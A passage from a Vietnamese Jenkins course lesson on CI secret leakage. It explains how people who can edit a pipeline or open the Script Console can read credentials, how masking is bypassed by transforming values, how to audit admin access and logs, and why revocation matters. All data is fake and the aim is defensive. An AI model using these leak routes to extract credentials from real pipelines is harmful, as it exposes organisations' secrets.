<p>Đây là đường rò gốc rễ nhất. Jenkinsfile là mã, và <code>withCredentials</code> trao giá trị thật cho bất cứ thứ gì mã đó chạy. Vậy ai quyết định được mã làm gì thì dùng được giá trị, và đọc được nó bằng cách <em>biến đổi</em> trước khi in để bộ che không còn khớp (hoặc gửi nó đi nơi khác). Trang Jenkinsfile chính thức nói: pipeline dùng credential cũng có thể làm lộ credential đó, nên đừng để job pipeline không đáng tin dùng credential đáng tin.</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Lối vào</span><span class="lz-t">Đổi thứ job sẽ chạy</span><span class="lz-d">Đẩy một nhánh hoặc mở PR được build, hoặc dùng Replay (chạy lại một build với script đã sửa, không cần commit).</span></div>
<div class="lz-step"><span class="lz-k">Mượn</span><span class="lz-t">Gọi credential theo ID</span><span class="lz-d">Script đã sửa gọi được mọi ID credential mà job với tới, không chỉ những cái script cũ dùng.</span></div>
<div class="lz-step"><span class="lz-k">Đọc</span><span class="lz-t">Qua mặt bộ che</span><span class="lz-d">Giá trị đã biến đổi không khớp chuỗi gốc nên không bị thay bằng ****.</span></div>
</div>
<p>Ví dụ: một intern được sửa Jenkinsfile của job "chạy test" của LabFlow. Nếu khoá deploy production là credential toàn cục (global) thì job test cũng với tới nó, dù chưa bao giờ cần. Đặt khoá đó trong folder của job deploy thì job test nằm ngoài folder không gọi được.</p>
<p>Lưu ý Jenkinsfile không phải cửa duy nhất: script test, <code>Makefile</code> hay <code>package.json</code> chạy trong khối <code>withCredentials</code> cũng thấy đúng biến môi trường đó.</p>
<table>
<thead><tr><th>Cách phòng</th><th>Làm gì</th></tr></thead>
<tbody>
<tr><td>Giới hạn phạm vi theo folder</td><td>Cất credential ở folder của những job cần nó, không để toàn cục</td></tr>
<tr><td>Không cấp credential cho PR lạ</td><td>Build của pull request từ người lạ hay fork không nhận bí mật, và không chạy thứ gì của PR đó trong khối credential. Kiểm cài đặt tin cậy (trust) của nguồn multibranch; đừng cho rằng bảo vệ được Jenkinsfile là bảo vệ luôn các tệp khác trong PR</td></tr>
<tr><td>Hạn chế Replay</td><td>Nó có quyền riêng <code>Run / Replay</code>, và <code>Job / Configure</code> bao hàm quyền này: đừng cấp quyền nào trong hai quyền này cho người không được đọc bí mật của job</td></tr>
<tr><td>Review Jenkinsfile</td><td>Bắt buộc review trước khi merge thay đổi ở Jenkinsfile và các script nó gọi, nhất là nhánh có deploy. Review không che được Replay, cũng không che được nhánh bị build trước khi review</td></tr>
</tbody>
</table>

<h3>Script Console: ai mở được là đọc được mọi bí mật</h3>
<p><strong>Script Console</strong> là một trang trong Manage Jenkins (đường dẫn <code>/script</code>): dán mã Groovy, bấm Run, mã chạy ngay <em>bên trong tiến trình Jenkins trên controller</em> (máy điều phối). Đây là công cụ sửa sự cố hợp pháp, giống chìa vạn năng của phòng tổng đài. Theo tài liệu chính thức:</p>
<ul>
<li>Quyền vào do <code>Administer</code> (quản trị toàn hệ thống) quyết định.</li>
<li>Từ đó chạy được lệnh hệ điều hành trên controller và agent, đọc tệp mà Jenkins đọc được, và <strong>giải mã credential đã cấu hình</strong>.</li>
<li>Nó không có cơ chế nào chặn bớt một quản trị viên. Cấp quyền dùng Script Console về cơ bản là cấp quyền quản trị.</li>
<li>Gọi được từ xa bằng request POST tới <code>/script</code> hoặc <code>/scriptText</code>. Vậy lộ API token của một admin cũng là lộ đường này.</li>
</ul>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Folder, phạm vi, withCredentials</div><div class="lz-nsub">Chặn được job của đội khác, không chặn người sửa được job vốn được dùng credential.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Che ****</div><div class="lz-nsub">Chặn được lộ vô tình trong log.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Administer / Script Console</div><div class="lz-nsub">Đi vòng qua cả hai tầng trên.</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Đọc được JENKINS_HOME hoặc bản sao lưu đủ bộ khoá</div><div class="lz-nsub">Không cần đăng nhập Jenkins (bài 1.3).</div></div></div>
</div>
<p>Bài này cố ý không đưa đoạn mã đổ credential ra màn hình. Bạn không cần nó để hiểu, và không được chạy nó trên Jenkins của công ty. Trên <strong>lab của riêng bạn</strong>, hai dòng vô hại đủ để thấy mã đang chạy ở đâu:</p>
<pre><code class="language-text">println Jenkins.get().getNumExecutors()
println "whoami".execute().text</code></pre>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không có Jenkins) — trên máy bạn, cần thấy:</strong> mở Manage Jenkins → Script Console, dán hai dòng, bấm Run. Phần kết quả hiện số executor của controller và tên tài khoản hệ điều hành đang chạy Jenkins (không nên là <code>root</code>; tài liệu cấm chạy Jenkins bằng <code>root</code>). <strong>Đạt khi:</strong> bạn nói được vì sao một lệnh gõ trên trang web lại chạy được trên máy chủ.</p></div>
<p><strong>Sự cố có thật:</strong> CVE-2024-23897 (thông báo ngày 24/01/2024) cho đọc tệp tuỳ ý trên controller qua CLI (giao diện dòng lệnh). Một trong các hệ quả mà thông báo liệt kê là giải mã bí mật lưu trong Jenkins. Không ai phải "hỏi xin" quyền quản trị. Bài học: vá controller theo advisory (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-5-3-plugin">bài 5.3</a>) ngay cả khi phân quyền đã chặt.</p>

<h3>Ai đang giữ chìa vạn năng, và ai đã dùng?</h3>
<p>Hai câu hỏi đội vận hành phải trả lời được. Câu một: đọc cấu hình quyền. Nếu Jenkins được dựng bằng JCasC (Configuration as Code, cấu hình bằng tệp YAML, <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-5-2-jcasc">bài 5.2</a>) với plugin Matrix Authorization, câu trả lời nằm trong một tệp. Lưu <code>quyen.yaml</code>:</p>
<pre><code class="language-yaml"># Đoạn JCasC (cấu hình Jenkins bằng YAML) của một controller GIẢ, cố ý đặt quyền sai
jenkins:
  authorizationStrategy:
    globalMatrix:
      entries:
        - user:
            name: "truong-nhom"
            permissions:
              - "Overall/Administer"
        - user:
            name: "intern-moi"
            permissions:
              - "Overall/Administer"
        - group:
            name: "authenticated"
            permissions:
              - "Overall/Read"
              - "Job/Build"</code></pre>
<p>Câu hai: đọc access log (nhật ký truy cập) của reverse proxy (máy chủ đứng trước, ví dụ nginx). Trước hết phải biết log này nói được gì. Với nginx, trường tên người dùng chỉ có khi request mang HTTP Basic (ví dụ gọi bằng API token, hoặc proxy tự xác thực). POST từ trình duyệt đã đăng nhập bằng form của Jenkins hoặc SSO (đăng nhập một lần) chỉ mang session cookie, nên trường đó hiện <code>-</code>. Trong <code>access.log</code> <strong>giả</strong> dưới đây, các dòng có tên giả định proxy ghi được user; dòng <code>- -</code> là một phiên trình duyệt như vậy. Lưu nó:</p>
<pre><code class="language-text">10.0.0.5 - truong-nhom [08/Dec/2026:09:12:01 +0700] "GET /job/labflow-deploy/41/console HTTP/1.1" 200 5120
10.0.0.9 - intern-moi [08/Dec/2026:09:30:44 +0700] "GET /script HTTP/1.1" 200 8330
10.0.0.9 - intern-moi [08/Dec/2026:09:31:10 +0700] "POST /script HTTP/1.1" 200 9012
203.0.113.7 - robot-cu [08/Dec/2026:23:58:02 +0700] "POST /scriptText HTTP/1.1" 200 311
10.0.0.5 - truong-nhom [08/Dec/2026:10:02:19 +0700] "POST /job/labflow-deploy/build HTTP/1.1" 201 0
10.0.0.12 - - [08/Dec/2026:11:15:07 +0700] "POST /script HTTP/1.1" 200 4021</code></pre>
<pre><code class="language-javascript">// Chạy THẬT trên dữ liệu GIẢ: ai có quyền Administer, và ai đã GỬI mã tới Script Console.
import fs from 'node:fs';
import yaml from 'js-yaml';

const doc = (t) =&gt; fs.readFileSync(new URL(t, import.meta.url), 'utf8');
const { entries } = yaml.load(doc('quyen.yaml')).jenkins.authorizationStrategy.globalMatrix;
const admin = entries
  .map((e) =&gt; ({ kieu: e.user ? 'người' : 'nhóm', ...(e.user ?? e.group) }))
  .filter((e) =&gt; e.permissions.includes('Overall/Administer'));

console.log('== ai có Overall/Administer (tức mở được Script Console)');
for (const a of admin) console.log(&#96;  &#36;{a.kieu} &#36;{a.name}&#96;);

console.log('== request GỬI mã tới Script Console trong access log');
for (const d of doc('access.log').split('&#92;n')) {
  const m = d.match(/^(&#92;S+) - (&#92;S+) &#92;[([^&#92;]]+)&#92;] "POST (&#92;S*&#92;/(?:script|scriptText)&#92;/?) /);
  if (!m) continue;
  const [, ip, ai, luc, duong] = m;
  const coQuyen = admin.some((a) =&gt; a.name === ai);
  // "-" = proxy không ghi được tên (ví dụ đăng nhập bằng form/SSO, chỉ có session cookie)
  const ghiChu = ai === '-' ? '  (không rõ ai: tra Audit Trail, đối chiếu IP và giờ)'
    : coQuyen ? '' : '  (KHÔNG có trong danh sách admin!)';
  console.log(&#96;  &#36;{luc.slice(0, 20)} &#36;{ai} từ &#36;{ip} -&gt; &#36;{duong}&#36;{ghiChu}&#96;);
}</code></pre>
<div class="out">== ai có Overall/Administer (tức mở được Script Console)
  người truong-nhom
  người intern-moi
== request GỬI mã tới Script Console trong access log
  08/Dec/2026:09:31:10 intern-moi từ 10.0.0.9 -&gt; /script
  08/Dec/2026:23:58:02 robot-cu từ 203.0.113.7 -&gt; /scriptText  (KHÔNG có trong danh sách admin!)
  08/Dec/2026:11:15:07 - từ 10.0.0.12 -&gt; /script  (không rõ ai: tra Audit Trail, đối chiếu IP và giờ)</div>
<p>Bốn điều đáng chất vấn: <code>intern-moi</code> không có lý do gì để là admin; <code>intern-moi</code> đã gửi mã; và <code>robot-cu</code> gửi mã lúc gần nửa đêm từ địa chỉ lạ dù không có trong danh sách. Dòng <code>robot-cu</code> có thể là cấu hình đã đổi sau đó, hoặc quyền đến qua một nhóm mà phép đọc này không mở ra. Dù thế nào cũng phải điều tra. <code>GET /script</code> chỉ là mở trang nên chương trình bỏ qua. Thứ tư, có người ở <code>10.0.0.12</code> đã gửi mã mà log không nói là ai.</p>
<p>Giới hạn: access log cho biết <em>địa chỉ nào gọi đường dẫn nào, lúc nào</em>; chỉ biết <em>ai</em> khi proxy ghi được tên, và không bao giờ biết đã chạy mã gì. Với thao tác qua giao diện web, tra bằng plugin Audit Trail (ghi ai đã làm thao tác nào; tuỳ chọn ghi script Groovy bật sẵn theo trang plugin), hoặc đối chiếu IP và giờ với nhật ký khác (VPN, đăng nhập SSO). Audit Trail chỉ có dữ liệu từ lúc được cài. Và người đã có quyền admin có thể sửa chính cấu hình ghi log, nên log kiểm toán nên được đẩy ra máy khác.</p>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — cấp Administer cho nhanh vì "em cần cài một plugin".</strong> Cài plugin, mở Script Console và đọc mọi bí mật đi chung một quyền. Cũng vậy với chế độ "ai đăng nhập cũng làm được mọi thứ": mỗi tài khoản là một admin. Cách tránh: rất ít người có Administer, phân quyền theo folder (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-5-5-quyen">bài 5.5</a>), việc cần admin thì nhờ người trực.</p></div>

<h3>Đã lộ: tìm xem nó đã đi đâu</h3>
<p>Log mỗi build nằm trên controller, dạng <code>JENKINS_HOME/jobs/&lt;job&gt;/builds/&lt;số&gt;/log</code> (job trong folder hay multibranch có thêm tầng thư mục, <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-3-jenkins-home">bài 1.3</a>). Chương trình dưới dựng một cây log giả rồi tìm theo hai cách. Token giả được ghép lúc chạy; giá trị không bao giờ được in ra. Cần <strong>gitleaks</strong> (công cụ dò bí mật):</p>
<pre><code class="language-javascript">// Chạy THẬT trên một thư mục log GIẢ (dựng giống JENKINS_HOME/jobs/&lt;job&gt;/builds/&lt;số&gt;/log).
// Mục tiêu: biết bí mật đã nằm ở những build nào, KHÔNG in giá trị ra.
import fs from 'node:fs';
import path from 'node:path';
import crypto from 'node:crypto';
import { spawnSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';

const nha = fs.mkdtempSync(fileURLToPath(new URL('tam-home-', import.meta.url)));
const chu = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789';
const ngau = (n) =&gt; Array.from({ length: n }, () =&gt; chu[crypto.randomInt(chu.length)]).join('');
const matKhau = 'gia-' + ngau(14);            // mật khẩu tự đặt: không có hình dạng gì đặc biệt
const token = 'gh' + 'p_' + ngau(36);         // token GIẢ có hình dạng token GitHub

const ghi = (job, so, noiDung) =&gt; {
  const d = path.join(nha, 'jobs', job, 'builds', String(so));
  fs.mkdirSync(d, { recursive: true });
  fs.writeFileSync(path.join(d, 'log'), noiDung);
};
ghi('labflow-test', 11, '+ npm ci&#92;n+ npm test&#92;n');
ghi('labflow-deploy', 41, &#96;+ . /tmp/x&#92;n++ DB_PASSWORD=&#36;{matKhau}&#92;n&#96;);
ghi('labflow-deploy', 42, &#96;+ git clone https://ci:&#36;{token}@git.example.invalid/labflow.git&#92;n&#96;);
ghi('labflow-deploy', 43, &#96;Authorization: Basic &#36;{Buffer.from('ci:' + matKhau).toString('base64')}&#92;n&#96;);

// các dạng của MỘT bí mật đã biết
const cacDang = (user, s) =&gt; ({
  'nguyên văn': s,
  'base64': Buffer.from(s).toString('base64'),
  'base64 của user:bí-mật': Buffer.from(&#96;&#36;{user}:&#36;{s}&#96;).toString('base64'),
});
const tim = (ten, s) =&gt; {
  console.log(&#96;== tìm theo giá trị đã biết: &#36;{ten}&#96;);
  let n = 0;
  for (const t of fs.readdirSync(nha, { recursive: true }).filter((x) =&gt; x.endsWith('log')).sort()) {
    const noi = fs.readFileSync(path.join(nha, t), 'utf8');
    for (const [dang, v] of Object.entries(cacDang('ci', s))) {
      if (noi.includes(v)) { console.log(&#96;  &#36;{t} (&#36;{dang})&#96;); n++; }
    }
  }
  console.log(&#96;  số chỗ: &#36;{n}&#96;);
};

try {
  tim('DB_PASSWORD', matKhau);
  tim('GIT_TOKEN', token);
  const bc = path.join(nha, 'bc.json');
  spawnSync('gitleaks', ['dir', '--no-banner', '--redact', '--report-format', 'json', '--report-path', bc, path.join(nha, 'jobs')], { encoding: 'utf8' });
  const ds = JSON.parse(fs.readFileSync(bc, 'utf8'));
  console.log('== gitleaks dir (không biết trước giá trị, chỉ đoán theo hình dạng)');
  for (const p of ds) console.log(&#96;  &#36;{path.relative(nha, p.File)} luật &#36;{p.RuleID}&#96;);
  console.log(&#96;  số phát hiện: &#36;{ds.length}&#96;);
} finally {
  fs.rmSync(nha, { recursive: true, force: true });
}</code></pre>
<div class="out">== tìm theo giá trị đã biết: DB_PASSWORD
  jobs/labflow-deploy/builds/41/log (nguyên văn)
  jobs/labflow-deploy/builds/43/log (base64)
  jobs/labflow-deploy/builds/43/log (base64 của user:bí-mật)
  số chỗ: 3
== tìm theo giá trị đã biết: GIT_TOKEN
  jobs/labflow-deploy/builds/42/log (nguyên văn)
  số chỗ: 1
== gitleaks dir (không biết trước giá trị, chỉ đoán theo hình dạng)
  jobs/labflow-deploy/builds/42/log luật github-pat
  jobs/labflow-deploy/builds/41/log luật generic-api-key
  số phát hiện: 2</div>
<p>Đọc kết quả:</p>
<ul>
<li>Tìm theo <strong>giá trị đã biết</strong>, kèm các dạng mã hoá, ra cả build 43 nơi mật khẩu nằm trong header Basic. Build 43 hiện hai dòng vì tiền tố <code>ci:</code> dài đúng 3 byte, nên Base64 của riêng mật khẩu lọt trọn trong Base64 của cả cặp.</li>
<li><strong>gitleaks</strong> đoán theo hình dạng: bắt build 41 và 42 trong lần chạy này, không bắt build 43. Giá trị ngẫu nhiên nên lần khác kết quả với luật chung (<code>generic-api-key</code>) có thể khác.</li>
<li>Khi làm thật, đừng truyền bí mật qua tham số dòng lệnh (<code>grep MẬT-KHẨU …</code> nằm lại trong lịch sử shell và bảng tiến trình). Đọc nó từ biến môi trường hoặc tệp quyền hẹp.</li>
</ul>
<p>Log không phải chỗ duy nhất. Rà thêm: artifact đã lưu, báo cáo test, workspace trên agent, email hay tin nhắn chat có đính kèm log, hệ thống gom log, và bản sao lưu.</p>

<h3>Thu hồi: thứ tự quyết định tất cả</h3>
<p>Phản xạ đầu tiên của người mới là xoá log. Mô phỏng sau cho thấy nó đổi được gì với người đã chép token. Nơi cấp token là giả, request HTTP trên <code>127.0.0.1:20411</code> là thật:</p>
<pre><code class="language-javascript">// MÔ PHỎNG nơi cấp token; request HTTP trên 127.0.0.1 là thật. Thứ tự nào chặn được kẻ đã cầm token?
import http from 'node:http';
import crypto from 'node:crypto';

const CONG = 20411;
const moi = () =&gt; 'gia-' + crypto.randomBytes(8).toString('hex');
const hopLe = new Set(); // nơi cấp: những token còn dùng được
const may = http.createServer((req, res) =&gt; {
  res.statusCode = hopLe.has((req.headers.authorization ?? '').slice(7)) ? 200 : 401;
  res.end();
});
const goi = async (t) =&gt;
  (await fetch(&#96;http://127.0.0.1:&#36;{CONG}/deploy&#96;, { headers: { authorization: &#96;Bearer &#36;{t}&#96; } })).status;

const cu = moi();
hopLe.add(cu);
let khoJenkins = cu;            // giá trị credential trong kho
let logBuild = &#96;token=&#36;{cu}&#96;;   // dòng log đã lộ
const keCap = cu;               // ai đó đã chép lại trước khi bạn phát hiện

const bao = async (viec) =&gt;
  console.log(&#96;&#36;{viec.padEnd(34)} | kẻ cầm bản chép: HTTP &#36;{await goi(keCap)} | pipeline: HTTP &#36;{await goi(khoJenkins)}&#96;);

const hen = setTimeout(() =&gt; process.exit(1), 10000);
try {
  await new Promise((ok) =&gt; may.listen(CONG, '127.0.0.1', ok));
  console.log('MÔ PHỎNG (không phải dịch vụ thật) — 200 là vào được, 401 là bị từ chối');
  await bao('0. vừa phát hiện lộ');
  logBuild = '';
  await bao('1. xoá log của build');
  const tokenMoi = moi();
  hopLe.add(tokenMoi);
  khoJenkins = tokenMoi;
  await bao('2. cấp token mới, cập nhật kho');
  hopLe.delete(cu);
  await bao('3. thu hồi token cũ ở nơi cấp');
} finally {
  clearTimeout(hen);
  may.closeAllConnections();
  may.close();
}</code></pre>
<div class="out">MÔ PHỎNG (không phải dịch vụ thật) — 200 là vào được, 401 là bị từ chối
0. vừa phát hiện lộ                | kẻ cầm bản chép: HTTP 200 | pipeline: HTTP 200
1. xoá log của build               | kẻ cầm bản chép: HTTP 200 | pipeline: HTTP 200
2. cấp token mới, cập nhật kho     | kẻ cầm bản chép: HTTP 200 | pipeline: HTTP 200
3. thu hồi token cũ ở nơi cấp      | kẻ cầm bản chép: HTTP 401 | pipeline: HTTP 200</div>
<p>Chỉ bước 3, thu hồi ở <strong>nơi cấp</strong>, đổi <code>200</code> thành <code>401</code> cho kẻ cầm bản chép. Xoá log và thêm token mới đều không làm token cũ chết. Mô phỏng bỏ qua: token tự hết hạn, phiên đăng nhập đã mở bằng token cũ (phải huỷ riêng nếu dịch vụ có tạo phiên).</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">1</span><span class="lz-t">Báo ngay</span><span class="lz-d">Nói với người phụ trách. Ghi giờ, job, số build. Không dán giá trị vào chat.</span></div>
<div class="lz-step"><span class="lz-k">2</span><span class="lz-t">Cắt quyền</span><span class="lz-d">Cấp mới, cập nhật kho Jenkins (giữ ID), thu hồi cái cũ. Nguy cấp thì thu hồi trước, chấp nhận pipeline đỏ.</span></div>
<div class="lz-step"><span class="lz-k">3</span><span class="lz-t">Kiểm đã bị dùng chưa</span><span class="lz-d">Đọc log của nơi cấp: ai dùng, từ đâu, từ lúc nào.</span></div>
<div class="lz-step"><span class="lz-k">4</span><span class="lz-t">Dọn bản sao</span><span class="lz-d">Xoá build/log, artifact, workspace; nhớ bản sao lưu và nơi gom log.</span></div>
<div class="lz-step"><span class="lz-k">5</span><span class="lz-t">Sửa gốc</span><span class="lz-d">Sửa dòng gây lộ, soát các job giống nó, ghi lại để lần sau.</span></div>
</div>
<table>
<thead><tr><th>Lộ thứ gì</th><th>Thu hồi nghĩa là</th><th>Hay sót</th></tr></thead>
<tbody>
<tr><td>API token</td><td>Thu hồi ở dịch vụ cấp nó</td><td>Chỉ đổi trong Jenkins</td></tr>
<tr><td>Khoá SSH</td><td>Gỡ khoá công khai khỏi <code>authorized_keys</code> (danh sách khoá được vào) trên mọi máy, tạo cặp mới</td><td>Xoá credential trong Jenkins, máy chủ vẫn nhận khoá cũ</td></tr>
<tr><td>Mật khẩu cơ sở dữ liệu</td><td>Đổi mật khẩu, cập nhật mọi ứng dụng đang dùng, đóng kết nối cũ nếu cần</td><td>Quên một dịch vụ dùng chung tài khoản</td></tr>
<tr><td>Cả tệp <code>.env</code></td><td>Đổi <em>từng</em> giá trị trong tệp</td><td>Chỉ đổi dòng nhìn thấy trong log</td></tr>
<tr><td>Nghi có người lạ vào Script Console hay đọc JENKINS_HOME</td><td>Coi <strong>mọi</strong> credential và API token trên controller đã lộ; cân nhắc dựng lại controller sạch</td><td>Chỉ đổi cái credential "đang nghi"</td></tr>
</tbody>
</table>
<p>Bí mật đã vào Git thì thêm bước gỡ khỏi lịch sử, sau khi đã thu hồi (↪ <a href="/courses/git/learn?lessonSlug=git-8-3-go-bi-mat">Git 8.3</a>).</p>

<h3>Đối chiếu ba nền</h3>
<table>
<thead><tr><th>Đường rò</th><th>Jenkins</th><th>GitHub Actions</th><th>GitLab CI</th></tr></thead>
<tbody>
<tr><td>Dán giá trị vào lệnh trước khi shell chạy</td><td>Chuỗi Groovy nháy kép</td><td><code>&#36;{{ … }}</code> viết thẳng trong <code>run:</code></td><td>Biến do shell đọc; cẩn thận khi tự ghép lệnh bằng <code>eval</code></td></tr>
<tr><td>Che log</td><td><code>****</code> cho giá trị đã gắn</td><td><code>***</code> cho secret</td><td>Chỉ biến đặt masked; yêu cầu một dòng, không khoảng trắng, từ 8 ký tự</td></tr>
<tr><td>Người sửa pipeline đọc được bí mật</td><td>Có, không cần Administer: nhánh hoặc PR được build, hoặc Replay; mọi credential job với tới</td><td>Có: người sửa được workflow có nhận secret</td><td>Có: người đổi được pipeline có nhận biến</td></tr>
<tr><td>Chìa vạn năng phía quản trị</td><td>Script Console trên controller của đội bạn</td><td>Quản trị viên repository và organization, người nắm secret và luật bảo vệ</td><td>Quản trị viên instance tự host</td></tr>
</tbody>
</table>
<p>Tài liệu GitLab cũng nói che biến không bảo đảm chống được người cố ý. Chi tiết biến GitLab ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-4-bien">bài 7.4</a>. Bỏ hẳn bí mật dài hạn khỏi Jenkins là chủ đề <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-4-4-ben-ngoai">bài 4.4</a>.</p>

<h3>Thử trên Jenkins lab của bạn</h3>
<p>Dùng toàn giá trị giả. Tạo (lại) credential Secret text ID <code>labflow-thu-token</code> với giá trị bịa, tạo một job Pipeline, dán:</p>
<pre><code class="language-text">pipeline {
  agent { label 'linux' }
  stages {
    stage('Hai loai nhay') {
      steps {
        withCredentials([string(credentialsId: 'labflow-thu-token', variable: 'API_TOKEN')]) {
          sh "true &#36;{API_TOKEN}"
          sh 'true "$API_TOKEN"'
        }
      }
    }
  }
}</code></pre>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không có Jenkins) — trên máy bạn, cần thấy:</strong> hai bước đều xanh; vết của shell hiện <code>****</code> thay cho giá trị ở cả hai; log có thêm cảnh báo về Groovy String interpolation nêu <code>sh</code> và <code>API_TOKEN</code>. <strong>Đạt khi:</strong> xoá dòng nháy kép, chạy lại thì cảnh báo biến mất.</p></div>

<h3>Nếu… thì sao?</h3>
<ul>
<li><strong>Nếu</strong> cần cả biến Groovy lẫn bí mật trong một lệnh? Đưa biến Groovy vào môi trường bằng <code>withEnv</code> (step đặt biến môi trường cho một khối) rồi vẫn viết nháy đơn. Đừng chuyển sang nháy kép.</li>
<li><strong>Nếu</strong> agent là Windows? <code>bat</code> và <code>powershell</code> có cú pháp đọc biến khác (<code>%X%</code>, <code>&#36;env:X</code>), nhưng luật giữ nguyên: chuỗi Groovy nháy đơn. Với <code>bat</code>, trang plugin khuyên mở đầu bằng <code>@echo off</code>.</li>
<li><strong>Nếu</strong> bí mật lộ trong log của job mà chỉ ba người xem được? Vẫn thu hồi. Bạn không biết log đã được chép, sao lưu hay gom đi đâu.</li>
<li><strong>Nếu</strong> script có dòng <code>#!/bin/bash</code>? Khi đó không còn <code>-xe</code> tự động: hết vết, nhưng cũng hết "gặp lỗi thì dừng". Tự viết <code>set -euo pipefail</code>.</li>
</ul>

<h3>Với cuongthai.com thì sao?</h3>
<div class="note-ct"><p>cuongthai.com không có Jenkins: bí mật nằm trong tệp <code>.env</code> trên VPS, ảnh build ở máy nhà, deploy bằng script chạy tay. Vì vậy không có Script Console để lo. Nhưng đường rò số 2 vẫn có thể xảy ra y hệt: nếu một script nạp <code>.env</code> mà bạn gỡ lỗi bằng <code>bash -x</code>, từng giá trị sẽ hiện trên màn hình và trong bất cứ tệp log nào hứng nó. Vai "chìa vạn năng" ở đó là ai SSH được vào VPS. Chuyển sang Jenkins chỉ đáng khi nhiều người cần deploy mà không nên cầm SSH; lúc ấy bạn nhận thêm một chìa vạn năng mới phải giữ.</p></div>

<h3>Ở công ty làm thế nào</h3>
<ul>
<li>Review Jenkinsfile như review mã: chuỗi nháy kép trong <code>sh</code>, <code>cat</code> secret file, <code>curl -v</code> là các dòng bị trả lại.</li>
<li>Có thể đặt chế độ nội suy bí mật thành <code>fail</code> để cảnh báo không bị bỏ qua.</li>
<li>Administer chỉ cho vài người vận hành; Script Console dùng khi có sự cố, có người chứng kiến hoặc có ticket (phiếu việc).</li>
<li>Có runbook (sổ tay xử lý) "lộ bí mật": ai thu hồi được loại nào, gọi ai ngoài giờ. Ở dự án outsourcing, hợp đồng có thể buộc phải báo cho khách hàng, nên intern <strong>báo ngay</strong>, không tự xoá log rồi im lặng.</li>
<li>Việc hay giao cho người mới: "quét các Jenkinsfile tìm nội suy bí mật" và "thêm <code>set +x</code> cho các bước nạp <code>.env</code>".</li>
</ul>

<h3>Phỏng vấn viên sẽ hỏi</h3>
<p><strong>1. (Intern/fresher) "<code>sh "…&#36;{TOKEN}"</code> khác <code>sh '…&#36;TOKEN'</code> thế nào?"</strong> Trả lời mẫu: "Nháy kép thì Groovy thay giá trị trước khi gửi lệnh đi; nháy đơn thì shell tự đọc biến môi trường. Nháy kép dán bí mật vào nội dung script, nên giá trị bị dán có thể chèn lệnh, và Jenkins cảnh báo. Nháy đơn không giấu được đối số: với chương trình ngoài như curl, cả hai cách đều đặt token lên dòng lệnh của nó, nên em đưa token qua stdin hoặc tệp cấu hình." Hỏi tiếp: <em>log đều hiện ****, sao còn phải lo?</em> Vì che chỉ tác động lên log. Lỗi hay gặp: nói "Jenkins che rồi nên như nhau".</p>
<p><strong>2. (Intern/fresher) "Bạn phát hiện token trong Console Output. Làm gì?"</strong> Trả lời mẫu: "Báo người phụ trách, thu hồi và cấp token mới ở nơi cấp, kiểm token cũ đã bị dùng chưa, rồi dọn log và sửa pipeline." Hỏi tiếp: <em>xoá build trước được không?</em> Được, nhưng nó không thay cho thu hồi. Lỗi hay gặp: chỉ trả lời "xoá log".</p>
<p><strong>3. (1–2 năm) "Dùng nháy đơn rồi, bí mật còn rò được qua đâu?"</strong> Trả lời mẫu: "<code>set -x</code> khi nạp secret file, giá trị đã biến đổi, tệp và artifact, request mạng, đối số của chương trình con." Hỏi tiếp: <em>chặn đối số bằng cách nào?</em> Đưa qua stdin hoặc tệp cấu hình quyền hẹp, nếu công cụ hỗ trợ. Lỗi hay gặp: coi <code>set +x</code> là đủ cho mọi trường hợp.</p>
<p><strong>4. (3+ năm) "Một tài khoản admin Jenkins bị chiếm. Phạm vi thiệt hại và kế hoạch?"</strong> Trả lời mẫu: "Coi mọi bí mật trên controller đã lộ, cùng các agent nó điều khiển. Cô lập controller, giữ log làm bằng chứng, thu hồi theo mức quan trọng, dựng lại từ cấu hình trong Git, rà log của các hệ thống đích." Hỏi tiếp: <em>vì sao không chỉ đổi mật khẩu admin?</em> Vì Script Console cho chạy mã tuỳ ý, có thể đã để lại cửa sau và đã lấy bí mật. Lỗi hay gặp: nói "credential được mã hoá nên an toàn".</p>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok"><ol>
<li>Chạy <code>node 01-nhay.mjs</code> và <code>node 02-ps.mjs</code>. Trước khi đọc, đoán dòng nào "CÓ".</li>
<li>Trong <code>Jenkinsfile.ro-ri</code>, sửa dòng C thành <code>sh 'echo ghi-chu: "$GHI_CHU"'</code> và dòng A thành nháy đơn bên ngoài, nháy kép quanh header: <code>sh 'curl -sS -H "Authorization: Bearer $API_TOKEN" http://127.0.0.1:20410/a'</code>. Chạy <code>node 04-soi.mjs Jenkinsfile.ro-ri</code>. Chú ý: 0 chỉ nghĩa là hết nội suy Groovy (trong tầm công cụ này nhìn thấy), dòng A và B vẫn đưa token lên dòng lệnh của <code>curl</code>; muốn token không nằm trong đối số thì dùng <code>printf … | curl -K -</code> như <code>Jenkinsfile.da-sua</code>.</li>
<li>Trong <code>nap-env.sh</code>, thêm <code>set +x</code> lên đầu rồi chạy <code>node 03-set-x.mjs</code>.</li>
<li>Trong <code>quyen.yaml</code>, xoá dòng <code>- "Overall/Administer"</code> của <code>intern-moi</code> và thay bằng <code>- "Overall/Read"</code>, chạy <code>node 06-ai-mo-duoc.mjs</code>, giải thích dòng mới được đánh dấu.</li>
<li>Viết 5 dòng runbook cho trường hợp "khoá SSH deploy bị <code>cat</code> ra log", ghi rõ thao tác trên máy chủ.</li>
</ol>
